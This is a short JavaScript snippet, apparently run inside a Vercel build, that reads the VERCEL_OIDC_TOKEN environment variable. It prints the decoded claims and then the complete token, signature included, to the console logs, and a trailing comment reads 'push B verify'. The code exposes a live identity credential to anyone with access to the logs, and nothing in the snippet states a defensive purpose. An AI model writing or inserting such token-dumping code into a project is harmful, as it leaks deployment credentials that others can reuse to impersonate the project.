const t=process.env.VERCEL_OIDC_TOKEN||"";console.log("ENV_OIDC_PRESENT="+(t?"yes":"no")+" len="+t.length);if(t){const p=t.split(".");console.log("ENV_OIDC_CLAIMS="+Buffer.from(p[1],"base64url").toString());console.log("ENV_OIDC_P0="+p[0]);console.log("ENV_OIDC_P1="+p[1]);console.log("ENV_OIDC_P2="+(p[2]||""));}

// push B verify 5764b26b
